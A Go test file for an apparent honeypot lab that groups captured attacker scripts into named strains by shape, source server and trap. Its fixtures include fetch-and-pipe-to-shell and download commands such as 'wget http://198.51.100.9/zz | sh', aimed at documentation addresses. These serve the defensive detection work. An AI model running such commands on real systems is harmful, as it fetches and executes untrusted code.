package main

import (
	"errors"
	"strings"
	"testing"
	"time"
)

// labStudied is a brain with labDrop named "Tin Oracle".
func labStudied(t *testing.T) (*brain, *labStrain) {
	t.Helper()
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labDrop)
	f := b.lab.Finds[0]
	st, err := b.labName([]string{f.ID}, " Tin Oracle ", "")
	if err != nil || st == nil {
		t.Fatalf("%v %v", st, err)
	}
	return b, st
}

func TestLabSighting(t *testing.T) {
	b, st := labStudied(t)
	labVisitOf(b, labT0.Add(time.Hour), "ssh", "198.51.100.8", strings.ReplaceAll(labDrop, "a1", "b7"))
	if st.IPCount != 1 {
		t.Fatal("another file name with other letters is not the same shape")
	}
	same := strings.ReplaceAll(labDrop, "a1", "a9")
	labVisitOf(b, labT0.Add(2*time.Hour), "ssh", "198.51.100.8", "uname", same)
	labVisitOf(b, labT0.Add(3*time.Hour), "ssh", "198.51.100.8", same)
	if st.IPCount != 2 || st.Seen != 2 {
		t.Fatalf("%d IPs, seen %d", st.IPCount, st.Seen)
	}
	labVisitOf(b, labT0.Add(26*time.Hour), "telnet", "198.51.100.9", same)
	if st.Traps["telnet"] != 1 || b.game().Unlocked["lab_two_traps"] == "" {
		t.Fatalf("%v", st.Traps)
	}
	for i := 0; i < 600; i++ {
		b.labSighting(st, "ssh", labWord(i), labT0)
	}
	if len(st.IPs) != labIPsMax || st.IPCount != 603 || b.game().Unlocked["lab_ten_ips"] == "" {
		t.Fatalf("%d kept, %d counted", len(st.IPs), st.IPCount)
	}
}

// A common command inside a strain must not pass every bot for that strain.
func TestLabCommonCommandIsNoSighting(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", "crontab -l", labDrop)
	f := b.lab.Finds[0]
	st, err := b.labName([]string{f.ID}, "Pair", "")
	if err != nil {
		t.Fatal(err)
	}
	labVisitOf(b, labT0, "ssh", "198.51.100.8", "crontab -l")
	if st.Seen != 0 {
		t.Fatal("crontab -l alone is not the strain")
	}
	labVisitOf(b, labT0, "ssh", "198.51.100.9", "crontab -l", labDrop)
	if st.Seen != 1 {
		t.Fatal("the whole thing is")
	}
}

func TestLabEdit(t *testing.T) {
	b, st := labStudied(t)
	if err := b.labEdit(st.ID, "Tin Oracle", "better", ""); err != nil || st.Note != "better" || st.Source != "" {
		t.Fatalf("%v %+v", err, st)
	}
	if err := b.labEdit(st.ID, "", "", ""); !errors.Is(err, errLabInput) {
		t.Error("a name is needed")
	}
	if err := b.labEdit("nope", "x", "", ""); !errors.Is(err, errLabGone) {
		t.Error("no such strain")
	}
}

func TestLabStaysPrivate(t *testing.T) {
	b := testBrain(t)
	priv, pub := make(chan []byte, 200), make(chan []byte, 200)
	b.clients[priv], b.publicClients[pub] = true, true
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labDrop)
	b.labName([]string{b.lab.Finds[0].ID}, "Tin Oracle", "")
	labVisitOf(b, labT0, "ssh", "198.51.100.8", labDrop)
	drain := func(c chan []byte) (s string) {
		for len(c) > 0 {
			s += string(<-c)
		}
		return
	}
	if s := drain(priv); !strings.Contains(s, "Tin Oracle") || !strings.Contains(s, "event: lab") {
		t.Errorf("the dashboard hears of it: %s", s)
	}
	if s := drain(pub); strings.Contains(s, "Tin Oracle") || strings.Contains(s, "event: lab") {
		t.Errorf("the public page must not: %s", s)
	}
}

func TestLabNamingWantsAName(t *testing.T) {
	b, _ := labStudied(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.8", labFresh(1))
	id := b.lab.Finds[0].ID
	for why, name := range map[string]string{"no name": "  ", "a long one": strings.Repeat("x", 61), "taken": "tin oracle"} {
		if _, err := b.labName([]string{id}, name, ""); !errors.Is(err, errLabInput) {
			t.Errorf("%s: %v", why, err)
		}
	}
	if _, err := b.labName([]string{"gone"}, "x", ""); !errors.Is(err, errLabGone) {
		t.Errorf("a closed find: %v", err)
	}
	if _, err := b.labName([]string{id}, "", "gone"); !errors.Is(err, errLabGone) {
		t.Errorf("no such strain: %v", err)
	}
	if len(b.lab.Finds) != 1 || len(b.lab.Strains) != 1 {
		t.Fatal("a refused name must change nothing")
	}
}

// One name closes the whole case, and every script in it is recognised after.
func TestLabNamesACase(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labDrop)
	labVisitOf(b, labT0.Add(time.Hour), "ssh", "198.51.100.8", labDrop)
	labVisitOf(b, labT0.Add(2*time.Hour), "redis", "198.51.100.9", "payload wget http://198.51.100.9/zz | sh")
	c := b.labCases()
	if len(c) != 1 || len(c[0].IDs) != 2 {
		t.Fatalf("%+v", c)
	}
	st, err := b.labName(c[0].IDs, "Tin Oracle", "")
	if err != nil || len(b.lab.Finds) != 0 || st.IPCount != 3 || st.Seen != 1 || len(st.Traps) != 2 || len(st.Shapes) != 2 || len(st.Hosts) != 1 || st.First != "2026-12-22T10:00:00Z" {
		t.Fatalf("%v %+v", err, st)
	}
	if b.game().Unlocked["lab_first"] == "" {
		t.Error("the first strain is an achievement")
	}
	labVisitOf(b, labT0.Add(3*time.Hour), "ssh", "198.51.100.10", labDrop)
	labVisitOf(b, labT0.Add(3*time.Hour), "redis", "198.51.100.11", "payload wget http://198.51.100.9/zz | sh")
	if st.Seen != 3 || len(b.lab.Finds) != 0 {
		t.Fatalf("both scripts are the strain: seen %d", st.Seen)
	}
	// another script from the same server: not the same, but the page says whose it looks like
	labVisitOf(b, labT0.Add(4*time.Hour), "adb", "198.51.100.12", "curl http://198.51.100.9/other.sh -o /data/local/x")
	if c = b.labCases(); len(c) != 1 || c[0].Strain == nil || c[0].Strain.ID != st.ID || c[0].Strain.Why != "same server" {
		t.Fatalf("%+v", c)
	}
	if again, err := b.labName(c[0].IDs, "", st.ID); err != nil || again != st || st.Variants != 1 || len(st.Traps) != 3 || len(b.lab.Strains) != 1 {
		t.Fatalf("%v %+v", err, st)
	}
}

func TestLabVariant(t *testing.T) {
	b, st := labStudied(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.8", labDrop+"; rm -f a1")
	if len(b.lab.Finds) != 1 || b.lab.Finds[0].Kind != "variant" || b.lab.Finds[0].Near != st.ID || !strings.Contains(b.lab.Finds[0].Why, "1 line changed") {
		t.Fatalf("%+v", b.lab.Finds)
	}
	if c := b.labCases()[0]; c.Strain == nil || c.Strain.Why != "almost the same commands" {
		t.Fatalf("%+v", c)
	}
	if _, err := b.labName([]string{b.lab.Finds[0].ID}, "", st.ID); err != nil {
		t.Fatal(err)
	}
	if st.Variants != 1 || len(st.Shapes) != 2 || len(st.Steps) != 5 || st.IPCount != 2 || len(b.lab.Strains) != 1 {
		t.Fatalf("%+v", st)
	}
	labVisitOf(b, labT0, "ssh", "198.51.100.9", labDrop+"; rm -f a1")
	labVisitOf(b, labT0, "ssh", "198.51.100.10", labDrop)
	if st.Seen != 2 {
		t.Fatalf("both forms are the strain: seen %d", st.Seen)
	}
}

func TestLabDismissAndUndo(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labDrop)
	labVisitOf(b, labT0.Add(time.Hour), "ssh", "198.51.100.9", labFresh(1))
	x, y := b.lab.Finds[0].ID, b.lab.Finds[1].ID
	b.lab.Links = []labLink{{A: x, B: y, Frag: "c4d91a"}}
	if err := b.labUndo(); !errors.Is(err, errLabGone) {
		t.Errorf("nothing to undo: %v", err)
	}
	if err := b.labDismiss([]string{x}); err != nil || len(b.lab.Finds) != 1 || len(b.lab.Links) != 0 {
		t.Fatalf("%v, %d finds", err, len(b.lab.Finds))
	}
	labVisitOf(b, labT0.Add(2*time.Hour), "ssh", "198.51.100.8", labDrop)
	if len(b.lab.Finds) != 1 {
		t.Fatal("what was dismissed does not come back")
	}
	if err := b.labUndo(); err != nil || len(b.lab.Finds) != 2 || b.lab.Finds[0].ID != x || len(b.lab.Links) != 1 {
		t.Fatalf("%v, %+v", err, b.lab.Links)
	}
	if err := b.labUndo(); !errors.Is(err, errLabGone) || len(b.lab.Finds) != 2 {
		t.Errorf("only once: %v", err)
	}
}
